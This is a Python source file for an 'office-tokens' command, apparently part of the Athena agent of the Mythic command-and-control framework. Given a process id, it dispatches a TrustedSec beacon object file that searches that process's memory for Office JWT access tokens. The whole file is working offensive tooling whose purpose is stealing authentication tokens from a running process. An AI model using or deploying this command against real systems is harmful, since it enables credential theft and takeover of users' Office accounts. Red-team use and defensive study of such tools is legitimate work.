from mythic_container.MythicCommandBase import *
from ..athena_utils.bof_utilities import CoffCommandBase, generate32bitInt

class OfficeTokensArguments(TaskArguments):
    def __init__(self, command_line, **kwargs):
        super().__init__(command_line, **kwargs)
        self.args = [
            CommandParameter(
                name="pid",
                type=ParameterType.String,
                description="Required: The pid of the process to search for tokens",
            ),
        ]

    async def parse_arguments(self):
        if len(self.command_line) > 0:
            if self.command_line[0] == "{":
                self.load_args_from_json_string(self.command_line)
        else:
            raise ValueError("Missing arguments")
    
    async def parse_dictionary(self, dictionary):
        self.load_args_from_dictionary(dictionary)

class OfficeTokensCommand(CoffCommandBase):
    cmd = "office-tokens"
    needs_admin = False
    help_cmd = """office-tokens -pid 1234
    
Credit: The TrustedSec team for the original BOF. - https://github.com/trustedsec/CS-Remote-OPs-BOF
    """
    description = "Searches memory for Office JWT Access Tokens"
    version = 1
    script_only = True
    is_exit = False
    is_file_browse = False
    is_process_list = False
    is_download_file = False
    is_upload_file = False
    is_remove_file = False
    supported_ui_features = []
    author = "@TrustedSec"
    argument_class = OfficeTokensArguments
    attackmapping = []
    attributes = CommandAttributes(
        supported_os=[SupportedOS.Windows],
        builtin=False,
        load_only=True
    )

    async def create_go_tasking(self, taskData: PTTaskMessageAllData) -> PTTaskCreateTaskingMessageResponse:
        pid = taskData.args.get_arg("pid")
        return await self.dispatch_bof(
            taskData,
            "trusted_sec_remote_bofs/office_tokens",
            "office_tokens.{arch}.o",
            encoded_args=[generate32bitInt(pid)],
        )

    async def process_response(self, task: PTTaskMessageAllData, response: any) -> PTTaskProcessResponseMessageResponse:
        pass

